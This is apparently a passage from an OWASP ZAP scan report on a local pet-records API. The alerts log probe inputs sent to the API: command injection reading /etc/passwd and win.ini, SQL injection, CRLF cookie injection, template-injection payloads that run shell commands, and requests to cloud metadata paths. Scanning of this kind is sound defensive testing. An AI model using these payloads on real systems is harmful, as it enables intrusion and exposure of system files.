* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("Set-cookie: Tamper=019756a5-38ce-4299-a5ba-74418c8ea0aa")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("\"+response.write(250,411*239,652)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("any?\nSet-cookie: Tamper=019756a5-38ce-4299-a5ba-74418c8ea0aa")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("any?\r\nSet-cookie: Tamper=019756a5-38ce-4299-a5ba-74418c8ea0aa")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("any?\r\nSet-cookie: Tamper=019756a5-38ce-4299-a5ba-74418c8ea0aa\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("any\nSet-cookie: Tamper=019756a5-38ce-4299-a5ba-74418c8ea0aa")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("any\r\nSet-cookie: Tamper=019756a5-38ce-4299-a5ba-74418c8ea0aa")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("any\r\nSet-cookie: Tamper=019756a5-38ce-4299-a5ba-74418c8ea0aa\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("lGrGEoXrmbevnMlCkhbcqJSitBOLtOFHbRHseGCJLPSqhqpqUBgEcqutcGyWXqaTBhvEpllJXqkWjBdSVViPnpJNSHOpHUoumggOJdTrXWCITPvYPyRiptDXuBcMWxMBcVWXLxGuUkTVRfxvKqrBfsGIjEsaMQMxpEQkEQPERFXbqkleTiaGpCPtkoLpRrYcVChTkjbtbtDwJhccDDlWqTEhqKGtvJEEvsMHsWjqBrsfbGwbHWugxdwoLEHMDaOhlgKXYkSCYvKgepSXHAWwXxAOChMCXovUeWPoaDPWREXDLVrxioemqTDBiwYuxDEWMudvtdMnBSmXJXjlGZDmfXUDeNRMiHXDscJrCqyIdYqbEdMCAwocpMYQyotkNIKoNubuEnRQEmaNBWZgOfYIRdTByWRvayHieOuqsgiZwhSaUkpqTSyrTeeGTJpJYRkgKdoaAXLVJohHVywOLLgUNvbDjEfWtqJkGKsufWmGrBNKYjHxKBjXPdlDLNOaoTL)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("response.write(250,411*239,652)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj 7905*3576 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj#set($x=9435*5441)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj#{3840*5548}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj${1272*8216}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj<%=8338*6384%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj<p th:text=\"${8522*2132}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{#2932*9408}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{3879*9520}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{@3843*7848}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{@math key=\"8796\" method=\"multiply\" operand=\"3490\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{{74600|add:46640}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{{8005*5588}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{{=6269*6496}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("zj{{print \"6442\" \"8241\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/computeMetadata/v1/
  * Node Name: `http://host.docker.internal:3299/computeMetadata/v1/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/latest/meta-data/
  * Node Name: `http://host.docker.internal:3299/latest/meta-data/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/metadata/instance
  * Node Name: `http://host.docker.internal:3299/metadata/instance ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/metadata/v1
  * Node Name: `http://host.docker.internal:3299/metadata/v1 ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/opc/v1/instance/
  * Node Name: `http://host.docker.internal:3299/opc/v1/instance/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/opc/v2/instance/
  * Node Name: `http://host.docker.internal:3299/opc/v2/instance/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/openstack/latest/meta_data.json
  * Node Name: `http://host.docker.internal:3299/openstack/latest/meta_data.json ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``


Instances: 1602

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Non-Storable Content ](https://www.zaproxy.org/docs/alerts/10049/)



##### Informational (Medium)

### Description

The response contents are not storable by caching components such as proxy servers. If the response does not contain sensitive, personal or user-specific information, it may benefit from being stored and cached, to improve performance.

* URL: http://host.docker.internal:3299/api/auth/me
  * Node Name: `http://host.docker.internal:3299/api/auth/me`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `no-store`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/dashboard
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/dashboard`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `no-store`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `PATCH `
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `no-store`
  * Other Info: ``

Instances: Systemic


### Solution

The content may be marked as storable by ensuring that the following conditions are satisfied:
The request method must be understood by the cache and defined as being cacheable ("GET", "HEAD", and "POST" are currently defined as cacheable)
The response status code must be understood by the cache (one of the 1XX, 2XX, 3XX, 4XX, or 5XX response classes are generally understood)
The "no-store" cache directive must not appear in the request or response header fields
For caching by "shared" caches such as "proxy" caches, the "private" response directive must not appear in the response
For caching by "shared" caches such as "proxy" caches, the "Authorization" header field must not appear in the request, unless the response explicitly allows it (using one of the "must-revalidate", "public", or "s-maxage" Cache-Control response directives)
In addition to the conditions above, at least one of the following conditions must also be satisfied by the response:
It must contain an "Expires" header field
It must contain a "max-age" response directive
For "shared" caches such as "proxy" caches, it must contain a "s-maxage" response directive
It must contain a "Cache Control Extension" that allows it to be cached
It must have a status code that is defined as cacheable by default (200, 203, 204, 206, 300, 301, 404, 405, 410, 414, 501).

### Reference


* [ https://datatracker.ietf.org/doc/html/rfc7234 ](https://datatracker.ietf.org/doc/html/rfc7234)
* [ https://datatracker.ietf.org/doc/html/rfc7231 ](https://datatracker.ietf.org/doc/html/rfc7231)
* [ https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html ](https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html)


#### CWE Id: [ 524 ](https://cwe.mitre.org/data/definitions/524.html)


#### WASC Id: 13

#### Source ID: 3

### [ Sec-Fetch-Dest Header is Missing ](https://www.zaproxy.org/docs/alerts/90005/)



##### Informational (High)

### Description

Specifies how and where the data would be used. For instance, if the value is audio, then the requested resource must be audio data and not any other type of resource.

* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}`
  * Method: `DELETE`
  * Parameter: `Sec-Fetch-Dest`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/me
  * Node Name: `http://host.docker.internal:3299/api/auth/me`
  * Method: `GET`
  * Parameter: `Sec-Fetch-Dest`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets%3Fq=q&species=
  * Node Name: `http://host.docker.internal:3299/api/pets (q,species)`
  * Method: `GET`
  * Parameter: `Sec-Fetch-Dest`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe")`
  * Method: `PATCH`
  * Parameter: `Sec-Fetch-Dest`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe")`
  * Method: `POST`
  * Parameter: `Sec-Fetch-Dest`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``

Instances: Systemic


### Solution

Ensure that Sec-Fetch-Dest header is included in request headers.

### Reference


* [ https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Dest ](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Dest)


#### CWE Id: [ 352 ](https://cwe.mitre.org/data/definitions/352.html)


#### WASC Id: 9

#### Source ID: 3

### [ Sec-Fetch-Mode Header is Missing ](https://www.zaproxy.org/docs/alerts/90005/)



##### Informational (High)

### Description

Allows to differentiate between requests for navigating between HTML pages and requests for loading resources like images, audio etc.

* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}`
  * Method: `DELETE`
  * Parameter: `Sec-Fetch-Mode`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/me
  * Node Name: `http://host.docker.internal:3299/api/auth/me`
  * Method: `GET`
  * Parameter: `Sec-Fetch-Mode`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe")`
  * Method: `PATCH`
  * Parameter: `Sec-Fetch-Mode`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe")`
  * Method: `POST`
  * Parameter: `Sec-Fetch-Mode`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
